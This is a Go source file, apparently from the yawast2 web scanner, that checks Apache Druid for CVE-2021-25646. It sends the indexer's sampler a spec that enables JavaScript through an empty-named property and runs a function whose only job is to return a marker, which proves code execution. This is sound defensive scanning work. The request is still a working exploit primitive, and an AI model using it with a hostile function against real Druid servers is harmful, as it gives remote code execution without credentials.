package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Druid{}) }

const ruleDruidJS = "app.druid.cve-2021-25646"

var (
	// druidPage recognizes the Druid web console.
	druidPage = regexp.MustCompile(`<title>Apache Druid</title>|content="Apache Druid console"`)
	// druidFixed is the first release that keeps JavaScript off.
	druidFixed, _ = versions.ParseVersion("0.20.1")
)

// Druid checks Apache Druid before 0.20.1 for CVE-2021-25646: a spec sent
// to the indexer's sampler (/druid/indexer/v1/sampler) can turn JavaScript
// on itself (an empty-named property, {"": {"enabled": "true"}}, read as
// the JavaScript configuration) and have its parser's function run, where
// JavaScript calls Java: code execution, and Druid asks for no credentials
// by default. Metasploit's apache_druid_js_rce runs a shell command this
// way.
//
// The check sends the sampler one inline row (no file is read) and a
// function that only returns a random marker and the product of two
// numbers, and looks for the product in the sampled row. The sampler only
// previews: it starts no task and stores nothing, so the check is safe. It
// runs where the collected pages show the Druid console, and not when
// /status shows 0.20.1 or later. Validated on 0.20.0 and 0.20.1 in
// test/labs/druid.
type Druid struct{}

func (Druid) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.druid",
		Name: "Apache Druid JavaScript code execution (CVE-2021-25646)",
		Description: "On Apache Druid, sends the indexer's sampler one inline row and a JavaScript parser function, with " +
			"JavaScript turned on in the request, that returns a marker and a product: the product in the sample means " +
			"the function ran. The sampler stores nothing.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "apache_druid", Versions: []string{"<0.20.1"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "druid", "rce"},
		Rules:         []string{ruleDruidJS},
	}
}

// druidBase is the base URL of the Druid console the collected pages show
// (or a collected redirect to unified-console.html leads to), or nil.
func druidBase(env *engine.Env) *url.URL {
	for _, ex := range pages(env) {
		var page *url.URL
		if loc := ex.Response.Header.Get("Location"); ex.Response.StatusCode/100 == 3 && strings.HasSuffix(loc, "/unified-console.html") {
			page, _ = ex.Request.URL.Parse(loc)
		} else if isHTML(ex) && druidPage.Match(ex.Body) {
			page = ex.Request.URL
		}
		if page == nil || !sameOrigin(page, env.Target) {
			continue
		}
		u := *page
		u.RawQuery, u.Fragment = "", ""
		u.Path = u.Path[:strings.LastIndex(u.Path, "/")+1]
		return &u
	}
	return nil
}

func (Druid) Run(ctx context.Context, env *engine.Env) error {
	base := druidBase(env)
	if base == nil {
		return nil
	}
	// /status names the version (open where the sampler is).
	if ex, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "status"}).String()); err == nil && ex.Response.StatusCode == http.StatusOK {
		var s struct {
			Version string `json:"version"`
		}
		if json.Unmarshal(ex.Body, &s) == nil {
			if v, ok := versions.ParseVersion(s.Version); ok && versions.Compare(v, druidFixed) >= 0 {
				return nil
			}
		}
	}

	b := make([]byte, 4)
	_, _ = rand.Read(b)
	marker := "yawast-" + hex.EncodeToString(b)
	x, y := airflowFactor(), airflowFactor()
	want := fmt.Sprintf("%s-%d", marker, x*y)
	function := fmt.Sprintf(`function(s){return {ts:"2020-01-01T00:00:00Z",yw:"%s-"+(%d*%d)}}`, marker, x, y)
	spec := map[string]any{
		"type": "index",
		"spec": map[string]any{
			"type":     "index",
			"ioConfig": map[string]any{"type": "index", "firehose": map[string]any{"type": "inline", "data": "yawast"}},
			"dataSchema": map[string]any{
				"dataSource": "yawast",
				"parser": map[string]any{"type": "string", "parseSpec": map[string]any{
					"format":         "javascript",
					"timestampSpec":  map[string]any{"column": "ts", "format": "auto"},
					"dimensionsSpec": map[string]any{},
					"function":       function,
					"":               map[string]any{"enabled": "true"},
				}},
			},
		},
		"samplerConfig": map[string]any{"numRows": 1},
	}
	body, _ := json.Marshal(spec)
	sampler := base.ResolveReference(&url.URL{Path: "druid/indexer/v1/sampler"})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, sampler.String(), bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = function
	ev.Highlight = want
	ev.Data = map[string]string{"function": function, "computed": want}
	env.Emit(finding.Finding{
		RuleID:     ruleDruidJS,
		Confidence: finding.ConfidenceCertain,
		Location:   finding.Location{URL: sampler.String(), Method: http.MethodPost},
		Evidence:   ev,
	})
	return nil
}
